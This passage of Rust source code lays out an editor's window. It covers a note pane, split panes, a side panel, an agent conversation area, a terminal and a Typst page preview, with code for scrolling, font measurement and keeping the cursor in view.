    /// its own pixels, by the page and the pane it is in; a number that
    /// changes when any of that does; what the last layout has to say of
    /// them to what shows them; and whether one of them has the keys.
    page_heights: HashMap<(String, usize), f32>,
    pages_version: u64,
    pages: web::Frame,
    in_output: bool,
    /// What floats over the note: the picture of the piece being edited, and
    /// what the preview has to say. Rectangles, pictures, text.
    float_quads: Vec<Quad>,
    float_images: Vec<Image>,
    float_text: Vec<(Buffer, Placed)>,
    /// The preview of a Typst note: how far it is scrolled, which note and
    /// which place of the cursor that was for, and the last picture shown of
    /// each page, to show until a newer one is made.
    preview_scroll: f32,
    preview_path: String,
    preview_followed: Option<(usize, i32)>,
    preview_pages: HashMap<usize, Arc<Picture>>,
    /// Where each page of it was last laid out, for finding what a click
    /// is on.
    preview_places: Vec<PagePlace>,
    /// Where the cursor was put by a click on a page: while it is still
    /// there, the pages are not moved to follow it.
    preview_held: Option<usize>,
    // Geometry from the last layout, for hit-testing and scrolling.
    preview_left: f32,
    preview_width: f32,
    tab_bar_height: f32,
    side_width: f32,
    body_top: f32,
    body_height: f32,
    status_left_x: f32,
    status_right_x: f32,
    status_text_y: f32,
}

impl Ui {
    pub fn new(
        fonts: &mut FontSystem,
        renderer: Renderer,
        width: u32,
        height: u32,
        scale: f32,
    ) -> Self {
        ICONS.get_or_init(|| icon_family(fonts));
        let small = Metrics::new(13.0, 18.0);
        let mut ui = Ui {
            theme: Theme::dark(),
            colours: Colours::default(),
            scale,
            width: width as f32,
            height: height as f32,
            pane: Pane::new(fonts),
            other: None,
            keys_right: None,
            animated: false,
            gliding: false,
            last_frame: None,
            tabs: Buffer::new(fonts, small),
            status_left: Buffer::new(fonts, small),
            status_right: Buffer::new(fonts, small),
            side: Buffer::new(fonts, small),
            side_tools: Buffer::new(fonts, small),
            side_scroll: 0.0,
            side_content: 0.0,
            side_list_top: 0.0,
            chrome_targets: Vec::new(),
            overlay_targets: Vec::new(),
            overlay_frame: None,
            overlay_modal: true,
            chrome: None,
            window_targets: Vec::new(),
            title_bar: None,
            frame_glyphs: HashMap::new(),
            tabs_x: 0.0,
            tabs_right: 0.0,
            page_scroll: 0.0,
            list_first: 0,
            wides: HashMap::new(),
            wides_font: String::new(),
            preedit: String::new(),
            typing_at: None,
            ime_quads: Vec::new(),
            ime_text: Vec::new(),
            pointer: (-1.0, -1.0),
            font: FONT_FAMILY.to_owned(),
            font_size: 15.0,
            advance_em: ADVANCE_EM,
            quads: Vec::new(),
            late_quads: Vec::new(),
            rounds: Vec::new(),
            float_rounds: Vec::new(),
            overlay_rounds: Vec::new(),
            images: Vec::new(),
            chrome_images: Vec::new(),
            overlay_quads: Vec::new(),
            overlay_images: Vec::new(),
            overlay_text: Vec::new(),
            pending_scroll: None,
            pending_lines: 0.0,
            numbers: Numbers::Off,
            counted: None,
            running: None,
            renderer,
            edges: None,
            agent_left: 0.0,
            agent_width: 0.0,
            agent_scroll: 0.0,
            agent_text: Vec::new(),
            agent_said: None,
            terminal: terminal::Pane::default(),
            page_heights: HashMap::new(),
            pages_version: 0,
            pages: web::Frame::default(),
            in_output: false,
            float_quads: Vec::new(),
            float_images: Vec::new(),
            float_text: Vec::new(),
            preview_scroll: 0.0,
            preview_path: String::new(),
            preview_followed: None,
            preview_pages: HashMap::new(),
            preview_places: Vec::new(),
            preview_held: None,
            preview_left: 0.0,
            preview_width: 0.0,
            tab_bar_height: 0.0,
            side_width: 0.0,
            body_top: 0.0,
            body_height: 0.0,
            status_left_x: 0.0,
            status_right_x: 0.0,
            status_text_y: 0.0,
        };
        ui.resize(width, height, scale);
        ui
    }

    pub fn resize(&mut self, width: u32, height: u32, scale: f32) {
        self.width = width.max(1) as f32;
        self.height = height.max(1) as f32;
        self.scale = scale;
        self.stale();
    }

    /// What is laid out of the note is of no use any more: it is laid out
    /// again, in both panes.
    fn stale(&mut self) {
        self.pane.body_key = None;
        if let Some(other) = &mut self.other {
            other.body_key = None;
        }
    }

    /// Whether the colours are dark on light: such a theme is drawn in
    /// another way than a dark one (see `gfx::target_format`).
    pub fn is_light(&self) -> bool {
        let Rgba(red, green, blue, _) = self.theme.background;
        (red as u32 * 299 + green as u32 * 587 + blue as u32 * 114) / 1000 > 140
    }

    /// Say that the bar across the top is the window's own, with its
    /// buttons on it, and how the window is; or that it is not, where
    /// something else draws the window's frame.
    pub fn set_chrome(&mut self, chrome: Option<Chrome>) {
        if self.chrome.is_some() != chrome.is_some() {
            self.stale();
        }
        self.chrome = chrome;
    }

    /// Ask for the view to move at the next layout.
    pub fn scroll(&mut self, scroll: Scroll) {
        match scroll {
            // By so many lines of text, as the wheel does it; and as with
            // the wheel, what is asked for twice before a frame is drawn
            // is gone twice as far.
            Scroll::Lines(delta) => self.pending_lines += delta as f32 * self.line_px(),
            _ => self.pending_scroll = Some(scroll),
        }
    }

    /// Say whether frames follow one another, as a window's do: the view
    /// can then glide to where it is going, a part of the way each frame.
    pub fn set_animated(&mut self, animated: bool) {
        self.animated = animated;
    }

    /// Whether the view has further to go, and so wants another frame laid
    /// out and drawn.
    pub fn is_gliding(&self) -> bool {
        self.gliding
    }

    /// Another vault is to be shown: what was kept for the last one is let
    /// go, and pictures are made by a renderer that looks for files in
    /// this one.
    pub fn new_vault(&mut self, renderer: Renderer) {
        self.renderer = renderer;
        self.pane.forget();
        self.other = None;
        self.page_heights.clear();
        self.counted = None;
        self.preview_pages.clear();
        self.preview_path.clear();
        self.preview_followed = None;
        self.preview_places.clear();
        self.preview_held = None;
        (self.side_scroll, self.agent_scroll, self.preview_scroll) = (0.0, 0.0, 0.0);
        self.agent_said = None;
    }

    /// Where down the window the first line laid out starts: at the top of
    /// the text, or above it by as much of the line as is scrolled past.
    fn text_top(&self) -> f32 {
        (self.body_top - self.pane.lift).round()
    }

    /// How long it has been since the last frame, in seconds. A frame after
    /// a pause is the first of whatever it starts, not a long one.
    fn frame_time(&mut self) -> f32 {
        let now = Instant::now();
        let since = self.last_frame.replace(now);
        match since.map(|last| now.duration_since(last).as_secs_f32()) {
            Some(since) if since < 0.1 => since.max(1.0 / 240.0),
            _ => 1.0 / 60.0,
        }
    }

    fn font_px(&self) -> f32 {
        snapped(self.font_size * self.scale, self.advance_em)
    }

    fn line_px(&self) -> f32 {
        (self.font_px() * 1.55).round()
    }

    fn small_px(&self) -> f32 {
        snapped(13.0 * self.scale, ADVANCE_EM)
    }

    fn small_line_px(&self) -> f32 {
        (self.small_px() * 1.4).round()
    }

    fn bar_height(&self) -> f32 {
        (self.small_line_px() + 12.0 * self.scale).round()
    }

    /// The size of line numbers: a little smaller than the text they number,
    /// whatever size that is set to.
    fn number_px(&self) -> f32 {
        snapped((self.font_px() * 13.0 / 15.0).max(6.0), ADVANCE_EM)
    }

    /// How typeset pieces should look to sit well in the text.
    fn look(&self) -> Look {
        let Rgba(r, g, b, _) = self.theme.text;
        Look::new([r, g, b], MATH_PT, self.font_px() * MATH_SCALE / MATH_PT)
    }

    /// What to ask the renderer for, for a piece of the note being shown.
    fn piece(&self, typeset: &Typeset) -> Piece {
        match typeset {
            Typeset::Math(source) => Piece::Math {
                source: source.clone(),
                syntax: self.pane.math,
                display: false,
            },
            Typeset::Display(source) => Piece::Math {
                source: source.clone(),
                syntax: self.pane.math,
                display: true,
            },
            Typeset::Typst(source) => Piece::Markup {
                source: source.clone(),
                // As wide as the column of text.
                width_pt: (self.pane.text_width / self.look().pixels_per_pt())
                    .floor()
                    .max(40.0) as u32,
                folder: self.pane.folder.clone(),
            },
            Typeset::Image(path) => {
                let per_pt = self.look().pixels_per_pt();
                // No taller than most of the window, in steps, so that a
                // window being resized does not ask for it over and over.
                let tallest = ((self.body_height * 0.8 / 50.0).floor() * 50.0).max(100.0);
                Piece::Image {
                    path: path.clone(),
                    folder: self.pane.folder.clone(),
                    // One of its pixels to one of the screen's, at the
                    // window's scale.
                    scale: (self.scale / per_pt * 1000.0).round() as u32,
                    widest_pt: (self.pane.text_width / per_pt).floor().max(8.0) as u32,
                    tallest_pt: (tallest / per_pt).floor() as u32,
                }
            }
        }
    }

    /// The picture of a piece, if it has been made.
    fn picture_of(&self, typeset: &Typeset) -> Option<Arc<Picture>> {
        let picture = match self.renderer.piece(&self.piece(typeset), &self.look())? {
            Outcome::Picture(picture) => picture,
            Outcome::Failed(_) | Outcome::Fetching(_) => return None,
        };
        // Math that is wider than the text is asked for again, to fit: all
        // of a long formula is shown, smaller, rather than as much of it as
        // there is room for. (Until that has been made, the wide one is
        // shown as far as it goes.)
        let math = matches!(typeset, Typeset::Math(_) | Typeset::Display(_));
        if math && picture.width as f32 > self.pane.text_width {
            let within = Piece::Within {
                piece: Box::new(self.piece(typeset)),
                widest_pt: self.widest_pt(),
            };
            if let Some(Outcome::Picture(fitted)) = self.renderer.piece(&within, &self.look()) {
                return Some(fitted);
            }
        }
        Some(picture)
    }

    /// How wide a piece that is fitted to the text may be, in points: in
    /// steps, so that a window being made wider or narrower does not ask
    /// for every long formula again at each pixel of the way.
    fn widest_pt(&self) -> u32 {
        let points = self.pane.text_width / self.look().pixels_per_pt();
        (((points - 1.0) / 8.0).floor() * 8.0).max(16.0) as u32
    }

    /// How wide a character is as the note sets it, as a part of the size
    /// it is set at. (A character the note's typeface has not got comes
    /// from another, and is as wide as that one makes it.)
    fn wide_of(&mut self, fonts: &mut FontSystem, c: char) -> f32 {
        if self.wides_font != self.font {
            self.wides.clear();
            self.wides_font = self.font.clone();
        }
        if let Some(wide) = self.wides.get(&c) {
            return *wide;
        }
        let family = self.font.clone();
        let attrs = Attrs::new().family(Family::Name(&family));
        let size = 64.0;
        let metrics = Metrics::new(size, size * 2.0);
        let mut probe = Buffer::new(fonts, metrics);
        let line = styled_line(c.to_string(), &attrs, &[]);
        set_body_lines(&mut probe, fonts, metrics, None, Wrap::None, vec![line]);
        let rows = probe.line_layout(fonts, 0);
        let wide = rows
            .and_then(|rows| rows.first().map(|row| row.w))
            .unwrap_or(0.0)
            / size;
        self.wides.insert(c, wide);
        wide
    }

    /// How far body text reaches above and below its baseline. Measuring
    /// also finds how wide a space is in the note's typeface.
    fn text_edges(&mut self, fonts: &mut FontSystem) -> (f32, f32) {
        let font_px = self.font_px();
        if let Some((size, ascent, descent)) = self.edges
            && size == font_px
        {
            return (ascent, descent);
        }
        let family = self.font.clone();
        let attrs = Attrs::new().family(Family::Name(&family));
        let metrics = Metrics::new(font_px, font_px * 2.0);
        let mut probe = Buffer::new(fonts, metrics);
        let line = styled_line("x\u{a0}".to_owned(), &attrs, &[]);
        set_body_lines(&mut probe, fonts, metrics, None, Wrap::None, vec![line]);
        let measured = probe.line_layout(fonts, 0).and_then(|rows| {
            let row = rows.first()?;
            let space = row
                .glyphs
                .last()
                .map_or(ADVANCE_EM * font_px, |glyph| glyph.w);
            Some((row.max_ascent, row.max_descent, space))
        });
        let (ascent, descent, space) =
            measured.unwrap_or((font_px, font_px * 0.3, ADVANCE_EM * font_px));
        self.edges = Some((font_px, ascent, descent));
        self.advance_em = if space > 0.0 {
            space / font_px
        } else {
            ADVANCE_EM
        };
        (ascent, descent)
    }

    /// Whether a point across the window is over the side panel.
    pub fn over_side(&self, x: f32) -> bool {
        // (A pointer that has left the window is over nothing in it.)
        (0.0..self.side_width).contains(&x)
    }

    /// Scroll the side panel by lines of text.
    pub fn scroll_side(&mut self, lines: f32) {
        // Held within what there is at the next layout.
        self.side_scroll = (self.side_scroll + lines * self.small_line_px()).max(0.0);
    }

    /// Say what an input method is composing, to be shown where it will go
    /// when it is typed. Nothing, when it is composing nothing.
    pub fn set_preedit(&mut self, text: &str) {
        self.preedit = text.to_owned();
    }

    /// Where in the window what is typed goes, as of the last layout: how
    /// far across, how far down, and how tall the line is there. It is
    /// where an input method puts what it offers.
    pub fn typing_at(&self) -> Option<(f32, f32, f32)> {
        self.typing_at.map(|at| (at.x, at.y, at.tall))
    }

    /// Scroll a list that is up, or the settings, by rows.
    pub fn scroll_list(&mut self, rows: isize) {
        // (Both are held within what there is at the next layout.)
        self.list_first = self.list_first.saturating_add_signed(rows);
        let row = (self.small_line_px() + 12.0 * self.scale).round();
        self.page_scroll = (self.page_scroll + rows as f32 * row).max(0.0);
    }

    /// Say where the pointer is. Returns what it is over now, so that the
    /// caller can tell when that has changed.
    pub fn point(&mut self, x: f32, y: f32, rope: &Rope) -> Option<Target> {
        self.pointer = (x, y);
        self.hit(x, y, rope)
    }

    /// Whether the pointer is in a rectangle.
    fn pointed(&self, rect: &Rect) -> bool {
        let (x, y) = self.pointer;
        x >= rect[0] && x < rect[2] && y >= rect[1] && y < rect[3]
    }

    /// The part of the window the note's text may draw into: the pane's
    /// own stretch of it.
    fn body_clip(&self) -> [f32; 4] {
        [
            self.pane.left,
            self.tab_bar_height,
            self.pane.right,
            self.body_top + self.body_height,
        ]
    }

    /// Whether a point across the window is over the conversation with an
    /// agent.
    pub fn over_agent(&self, x: f32) -> bool {
        self.agent_width > 0.0 && x >= self.agent_left
    }

    /// Scroll the conversation by lines of text: back to what was said
    /// earlier, or on to the latest.
    pub fn scroll_agent(&mut self, lines: f32) {
        // Held within what there is at the next layout.
        let by = lines * self.small_line_px();
        self.agent_scroll = (self.agent_scroll - by).max(0.0);
    }

    /// Whether a point across the window is over the preview of a Typst
    /// note.
    pub fn over_preview(&self, x: f32) -> bool {
        self.preview_width > 0.0 && x >= self.preview_left
    }

    /// Scroll the preview by lines of text.
    pub fn scroll_preview(&mut self, lines: f32) {
        // Clamped to the pages at the next layout.
        self.preview_scroll = (self.preview_scroll + lines * self.line_px()).max(0.0);
    }

    /// The place on a page of the preview that a point in the window is
    /// at, if it is on one: in the page's own points, whatever size the
    /// page is drawn at.
    fn page_at(&self, x: f32, y: f32) -> Option<Target> {
        let on = |place: &&PagePlace| {
            let seen = place.seen;
            x >= seen[0] && x < seen[2] && y >= seen[1] && y < seen[3]
        };
        let place = self.preview_places.iter().find(on)?;
        let thousandths = |pixels: f32| (pixels / place.pixels_per_pt * 1000.0).round() as i32;
        Some(Target::Page(
            place.page,
            thousandths(x - place.x),
            thousandths(y - place.y),
        ))
    }

    /// Ask where in the note what is at a place on a page of its preview
    /// was written (the place as [`Target::Page`] has it). The answer is
    /// not waited for: it is taken ([`Self::take_written`]) once it has
    /// been found, which the window is woken for.
    pub fn find_written(&self, page: usize, x: i32, y: i32) {
        let points = |thousandths: i32| thousandths as f32 / 1000.0;
        self.renderer
            .find_written(&self.preview_path, page, points(x), points(y));
    }

    /// Where what was last asked after was written, once: the note, and
    /// how many bytes into its text. Nothing, if that is not yet known, or
    /// nothing of the note's own was there.
    pub fn take_written(&self) -> Option<(String, usize)> {
        let written = self.renderer.take_written()?;
        Some((written.path, written.byte))
    }

    /// Say that the cursor has been put where a click on a page was
    /// written. The pages are then not moved to follow it there: what was
    /// clicked on stays where it was clicked.
    pub fn hold_preview(&mut self, cursor: usize) {
        self.preview_held = Some(cursor);
    }

    /// Say whether a Typst package that is not on the machine is fetched,
    /// as the settings have it.
    pub fn set_fetching(&self, on: bool) {
        self.renderer.set_fetching(on);
    }

    /// Have the PDF of a Typst note made, off to one side: the workspace
    /// that asked for it is told when the file is written, or why not.
    pub fn export(&self, export: folio_app::Export) {
        let (path, text, file) = (
            export.path.clone(),
            export.text.clone(),
            export.file.clone(),
        );
        self.renderer
            .export(&path, text, file, move |written| export.done(written));
    }

    /// Wait for everything asked of the renderer so far, for drawing a
    /// frame that must be complete.
    pub fn wait_for_pictures(&self, limit: Duration) {
        self.renderer.wait_idle(limit);
    }

    /// Goes up each time the renderer has made something new to show.
    pub fn pictures_made(&self) -> u64 {
        self.renderer.generation()
    }

    /// Lay out a frame with every picture it calls for in place, waiting for
    /// them to be made. For frames drawn once, such as a screenshot.
    pub fn layout_complete(&mut self, fonts: &mut FontSystem, view: &mut View<'_>) {
        let mut seen = None;
        // A picture arriving can call for another (a page of a preview once
        // the preview is compiled), so go round until nothing new comes.
        for _ in 0..12 {
            self.layout(fonts, view);
            self.wait_for_pictures(Duration::from_secs(60));
            let made = self.pictures_made();
            if seen == Some(made) {
                break;
            }
            seen = Some(made);
        }
    }

    /// Lay out a frame. Scrolls just enough to keep the cursor on screen.
    pub fn layout(&mut self, fonts: &mut FontSystem, view: &mut View<'_>) {
        // The typeface and size the note is to be shown in.
        let font = if view.font.is_empty() {
            FONT_FAMILY
        } else {
            view.font
        };
        // The colours it is to be shown in.
        if self.colours != *view.theme {
            self.colours = view.theme.clone();
            self.theme = Theme::of(&self.colours);
            self.stale();
        }
        let size = view.font_size.clamp(8.0, 48.0);
        if self.font != font || self.font_size != size {
            self.font = font.to_owned();
            self.font_size = size;
            self.stale();
            self.edges = None;
        }
        self.chrome_targets.clear();
        let pad = (28.0 * self.scale).round();
        let line_px = self.line_px();
        let status_height = self.bar_height();
        self.tab_bar_height = match (self.chrome, view.tabs.len()) {
            // The window's own bar is always there, and the tabs are on it.
            (Some(_), _) => (self.bar_height() + 4.0 * self.scale).round(),
            (None, 2..) => self.bar_height(),
            (None, _) => 0.0,
        };
        self.side_width = match view.panel {
            Some(_) => (264.0 * self.scale).min(self.width * 0.4).round(),
            None => 0.0,
        };

        // The conversation with an agent has the right-hand side of the
        // window, where there is room for it beside the note.
        let free = self.width - self.side_width;
        self.agent_width = match view.agent {
            Some(_) if free >= 520.0 * self.scale => (free * 0.4)
                .clamp(300.0 * self.scale, 520.0 * self.scale)
                .round(),
            // A window too narrow for both: while the conversation has the
            // keys, or is asking something, it has the room, so that what
            // is typed and what is asked can be seen. The note has it back
            // when the keys go back to the note.
            Some(talk) if talk.focused || talk.asking.is_some() => free.max(0.0).round(),
            _ => 0.0,
        };
        self.agent_left = self.width - self.agent_width;

        // Two panes share the note's room, where it is wide enough for
        // two. Where it is not, the pane with the keys has all of it, and
        // the other is out of sight until the keys go to it.
        let beside = free - self.agent_width;
        let two = view.other.is_some() && beside >= 2.0 * NARROWEST_PANE * self.scale;

        // A Typst note shares the window with its typeset pages, unless an
        // agent has that side of it, or a second pane.
        let typst_note = view.path.ends_with(".typ");
        let pages = typst_note && view.preview && self.agent_width == 0.0 && view.other.is_none();
        self.preview_width = if pages && beside >= 480.0 * self.scale {
            (beside / 2.0).round()
        } else {
            0.0
        };
        self.preview_left = self.width - self.preview_width;

        self.numbers = view.numbers;
        self.running = view.running.map(str::to_owned);
        self.body_top = (self.tab_bar_height + pad * 0.8).round();
        // A terminal has the foot of the window, under the note and under
        // whatever is beside the note.
        let below = status_height + self.place_terminal(view.terminal, status_height);
        self.body_height = (self.height - self.body_top - below).max(line_px);

        // Everything below is drawn afresh, by each pane in its turn and
        // then by what is around them.
        self.quads.clear();
        self.rounds.clear();
        self.images.clear();
        self.chrome_images.clear();
        self.float_quads.clear();
        self.float_rounds.clear();
        self.float_images.clear();
        self.float_text.clear();
        self.gliding = false;
        self.typing_at = None;
        // What there is to say of pages of output is said afresh too: the
        // notes in the panes, and every page in them, in view or not.
        self.in_output = view.in_output;
        self.pages = web::Frame {
            covered: !matches!(view.overlay, Overlay::None),
            scale: self.scale,
            ..web::Frame::default()
        };
        let shown = [
            Some((view.path, view.outputs)),
            (view.other.as_ref()).map(|other| (other.path, other.outputs)),
        ];
        for (note, outputs) in shown.into_iter().flatten() {
            self.pages.notes.push(note.to_owned());
            let pages = outputs.iter().filter_map(|output| output.page.as_ref());
            (self.pages.pages).extend(pages.map(|(page, _)| (note.to_owned(), page.clone())));
        }
        let shared = Shared {
            rendered: view.rendered,
            smooth: view.smooth,
            spelling: view.spelling,
            completion: view.completion,
            covered: !matches!(view.overlay, Overlay::None),
            elsewhere: view.agent.is_some_and(|talk| talk.focused)
                || self.terminal.has_keys
                || view.in_output,
            moment: self.frame_time(),
            below,
        };
        // Where text is being typed in the note, for whichever pane shows
        // that place: a word is not marked as misspelled while it is typed.
        let typing = (view.editor.mode() == Mode::Insert).then(|| view.editor.line_col());

        // The note's room: what the side panel, the conversation and the
        // pages leave.
        let (from, to) = (
            self.side_width,
            self.width - self.agent_width - self.preview_width,
        );
        // What is kept of each pane stays with its side of the window when
        // the keys go from one to the other.
        let keys_right = (view.other.as_ref().filter(|_| two)).map(|other| other.left);
        if let (Some(was), Some(is), Some(other)) =
            (self.keys_right, keys_right, self.other.as_mut())
            && was != is
        {
            std::mem::swap(&mut self.pane, other);
        }
        self.keys_right = keys_right;
        match view.other.as_mut().filter(|_| two) {
            Some(other) => {
                // Halves, with a hairline between them.
                let hair = self.scale.round().max(1.0);
                let middle = ((from + to - hair) / 2.0).round();
                let (left, right) = ((from, middle), (middle + hair, to));
                let (mine, theirs) = match other.left {
                    true => (right, left),
                    false => (left, right),
                };
                // The pane without the keys has its turn first: for as
                // long as it takes, it is the pane being laid out.
                let mut pane = (self.other.take()).unwrap_or_else(|| Pane::new(fonts));
                (pane.left, pane.right) = theirs;
                std::mem::swap(&mut self.pane, &mut pane);
                let mut showing = Showing {
                    path: other.path,
                    typst_math: other.typst_math,
                    others: &other.others,
                    problems: other.problems,
                    outputs: (other.outputs, other.outputs_version),
                    keys: false,
                    typing: None,
                    side: usize::from(!other.left),
                };
                match &mut other.note {
                    Beside::Note(editor) => {
                        self.lay_pane(fonts, editor, other.scroll_top, showing, shared)
                    }
                    // The one note from its other place: the editor looks
                    // from there while this pane is laid out, and back.
                    Beside::Same(aside) => {
                        showing.typing = typing;
                        view.editor.swap_view(aside);
                        self.lay_pane(fonts, view.editor, other.scroll_top, showing, shared);
                        view.editor.swap_view(aside);
                    }
                }
                std::mem::swap(&mut self.pane, &mut pane);
                self.other = Some(pane);
                // (As far down as the panes go: to the status line, or
                // to the terminal's pane, which is under both.)
                self.quads.push(Quad {
                    x: middle,
                    y: self.tab_bar_height,
                    w: hair,
                    h: (self.body_top + self.body_height - self.tab_bar_height).max(0.0),
                    color: self.theme.panel_border,
                });
                (self.pane.left, self.pane.right) = mine;
            }
            None => {
                // One pane. If the other has just been closed, what was
                // kept of the one that is left is kept still: whichever
                // of them was at this place in this note.
                if let Some(other) = self.other.take() {
                    let here = |pane: &Pane| {
                        pane.lift_of == view.path && pane.top_line == *view.scroll_top
                    };
                    if !here(&self.pane) && here(&other) {
                        self.pane = other;
                    }
                }
                (self.pane.left, self.pane.right) = (from, to);
            }
        }
        let showing = Showing {
            path: view.path,
            typst_math: view.typst_math,
            others: &view.others,
            problems: view.problems,
            outputs: (view.outputs, view.outputs_version),
            keys: true,
            typing: None,
            // (To the right of the other pane, if that is to its left.)
            side: usize::from(keys_right == Some(true)),
        };
        self.lay_pane(fonts, view.editor, view.scroll_top, showing, shared);

        let editor = &mut *view.editor;
        let cursor_line = editor.line_col().0;
        let beside = view.other.as_ref().map(|other| other.tab);
        self.layout_tabs(fonts, &view.tabs, (view.active, beside), pad);
        self.layout_frame();
        self.layout_side(
            fonts,
            view.panel,
            view.outline,
            view.labels,
            view.path,
            cursor_line,
            status_height,
        );
        self.layout_status(
            fonts,
            editor,
            view.path,
            view.problem,
            (view.connected, view.agent.is_some_and(|talk| talk.focused)),
            pad,
            status_height,
        );

        self.layout_agent(fonts, view.agent, below);
        self.layout_terminal(fonts, view.terminal);

        self.overlay_quads.clear();
        self.overlay_rounds.clear();
        self.overlay_images.clear();
        self.overlay_text.clear();
        self.overlay_targets.clear();
        self.overlay_frame = None;
        self.overlay_modal = true;
        match view.overlay {
            Overlay::None => {}
            Overlay::Menu(menu) => self.layout_menu(fonts, menu, pad, status_height),
            Overlay::Picker(picker) => self.layout_picker(fonts, picker, pad),
            Overlay::Input(input) => self.layout_input(fonts, input, pad),
            Overlay::Settings(page) => self.layout_settings(fonts, page, pad, status_height),
        }
        self.layout_preedit(fonts);
        // What floats over the note, which a page of output cannot be
        // under: suggestions, and what is being composed.
        let floats = self.float_quads.iter().chain(&self.ime_quads);
        (self.pages.floats)
            .extend(floats.map(|quad| [quad.x, quad.y, quad.x + quad.w, quad.y + quad.h]));
    }

    /// Lay a note out in the pane whose turn it is, which is `self.pane`
    /// for as long as this takes: its text from where its view is, moved
    /// as far as was asked and as its cursor needs; what is drawn around
    /// the text; and its cursor.
    fn lay_pane(
        &mut self,
        fonts: &mut FontSystem,
        editor: &mut Editor,
        scroll_top: &mut usize,
        showing: Showing<'_>,
        shared: Shared<'_>,
    ) {
        let keys = showing.keys;
        let pad = (28.0 * self.scale).round();
        let line_px = self.line_px();
        let typst_note = showing.path.ends_with(".typ");
        self.pane.side = showing.side;
        self.pane.math = if showing.typst_math {
            MathSyntax::Typst
        } else {
            MathSyntax::Latex
        };
        self.pane.folder = showing
            .path
            .rsplit_once('/')
            .map_or(String::new(), |(folder, _)| folder.to_owned());

        // Line numbers get a margin as wide as the last line's number.
        let digits = written_lines(editor.rope()).to_string().len().max(3) as f32;
        let gutter = match self.numbers {
            Numbers::Off => 0.0,
            _ => ((digits + 2.5) * ADVANCE_EM * self.number_px()).round(),
        };
        let margin = pad.max(gutter);
        let area = self.pane.right - self.pane.left;
        self.pane.text_width = (MAX_COLUMNS * ADVANCE_EM * self.font_px())
            .min(area - margin - pad)
            .max(line_px);
        self.pane.body_left =
            (self.pane.left + ((area - self.pane.text_width) / 2.0).max(margin)).round();
        let rows = (self.body_height / line_px).floor().max(1.0) as usize;

        // What a command asked the view to move by is the wheel's to see
        // to, in the pane the keys are in now.
        if keys {
            self.pane.wheel += std::mem::take(&mut self.pending_lines);
        }
        let last_line = editor.rope().len_lines() - 1;
        // The pane without the keys stays on the text it was showing: if
        // the note has changed since (what is typed in the other pane is
        // typed in this note too, where both show it), the line that was
        // first in view is found again, wherever it is now.
        if let Some((revision, first)) = self.pane.held.take()
            && !keys
            && revision != editor.revision()
            && self.pane.lift_of == showing.path
            && self.pane.top_line == *scroll_top
            && let Some(pos) = editor.resolve(&first)
        {
            let rope = editor.rope();
            self.pane.top_line = rope.char_to_line(pos.min(rope.len_chars()));
            *scroll_top = self.pane.top_line;
        }
        // Another note, or this one somewhere else, starts at the top of a
        // line and stays where it is put.
        if self.pane.lift_of != showing.path || self.pane.top_line != *scroll_top {
            self.pane.lift_of = showing.path.to_owned();
            (self.pane.lift, self.pane.wheel, self.pane.adrift) = (0.0, 0.0, None);
        }
        self.pane.top_line = (*scroll_top).min(last_line);
        let cursor_line = editor.line_col().0;
        let glides = self.animated && shared.smooth;
        let moment = shared.moment;
        let shown = Shown {
            rows,
            path: showing.path,
            rendered: shared.rendered,
            outputs: showing.outputs,
        };

        // The cursor's line put at the top, the middle or the foot of the
        // view. It is put at the top, and the view then taken up the note
        // by as much room as is wanted above it: measured, since a line may
        // be several rows tall, or have a picture in it. The view ends on
        // the start of a line, as it does in Vim.
        // (By so many lines is the wheel's way, and was added to what the
        // wheel has asked for. And it is asked of the pane with the keys.)
        let asked = match keys {
            true => self.pending_scroll.take(),
            false => None,
        };
        if let Some(Scroll::Center | Scroll::Top | Scroll::Bottom) = asked {
            self.pane.top_line = cursor_line.min(last_line);
            (self.pane.lift, self.pane.wheel, self.pane.adrift) = (0.0, 0.0, None);
            self.build(fonts, editor, shown);
            let tall = (self.pane.body.layout_runs())
                .filter(|run| run.line_i == 0)
                .map(|run| run.line_top + run.line_height)
                .fold(0.0, f32::max);
            let above = match asked {
                Some(Scroll::Center) => (self.body_height - tall) / 2.0,
                Some(Scroll::Bottom) => self.body_height - tall,
                _ => 0.0,
            };
            if above >= 1.0 {
                self.shift(fonts, editor, shown, -above.floor());
                // Part of a line showing at the top: in the middle, the
                // whole of that line is shown; at the foot, none of it, or
                // the cursor's line would be cut off.
                if self.pane.lift > 0.0 && asked == Some(Scroll::Bottom) {
                    self.pane.top_line = (self.pane.top_line + 1).min(cursor_line);
                }
                self.pane.lift = 0.0;
            }
        }

        // What the wheel asked for: all of it at once, or a part of it in
        // each frame. The cursor is taken along.
        if self.pane.wheel.abs() >= 0.5 {
            let step = match glides {
                true => ease(self.pane.wheel, moment),
                false => self.pane.wheel,
            };
            let moved = self.shift(fonts, editor, shown, step);
            self.pane.wheel -= step;
            // At either end of the note there is no further to go.
            if (moved - step).abs() > 0.5 {
                self.pane.wheel = 0.0;
            }
            self.take_cursor_along(fonts, editor, shown);
        } else {
            self.pane.wheel = 0.0;
        }

        // Then just far enough for the cursor to be in view, and no
        // further: to the pixel, not to the line, since a line with a
        // picture in it can be most of the window tall.
        let (cursor_line, cursor_col) = editor.line_col();
        let cursor_byte = byte_offset(editor.rope(), cursor_line, cursor_col);
        let mut following = false;
        if self.pane.adrift != Some((editor.cursor(), editor.revision())) {
            self.pane.adrift = None;
            let mut straight = !glides;
            for _ in 0..rows + 4 {
                match self.out_of_view(fonts, editor, shown, cursor_line, cursor_byte) {
                    // Not among the lines laid out: straight to where it is.
                    None => {
                        self.pane.top_line = match cursor_line < self.pane.top_line {
                            true => cursor_line,
                            false => (cursor_line + 1)
                                .saturating_sub(rows)
                                .max(self.pane.top_line + 1)
                                .min(cursor_line),
                        };
                        self.pane.lift = 0.0;
                        straight = true;
                    }
                    Some(far) if far.abs() < 0.5 => break,
                    Some(far) if straight => {
                        if self.shift(fonts, editor, shown, far).abs() < 0.5 {
                            break;
                        }
                    }
                    Some(far) => {
                        let step = ease(far, moment);
                        let moved = self.shift(fonts, editor, shown, step);
                        // (Still on the way only if this was some of the
                        // way: where there is no further to go, the view
                        // is where it will be.)
                        following = (far - step).abs() >= 0.5 && moved.abs() >= 0.01;
                        break;
                    }
                }
            }
        }
        // (Either pane on its way somewhere wants the next frame.)
        self.gliding |= glides && (following || self.pane.wheel.abs() >= 0.5);
        self.build(fonts, editor, shown);
        let caret = self
            .row_of(cursor_line)
            .and_then(|row| self.caret(row, cursor_byte));
        *scroll_top = self.pane.top_line;
        // The editor is told how many of the note's lines are in view, for
        // the keys that go by that (`H`, `M`, `L`, a page up or down): the
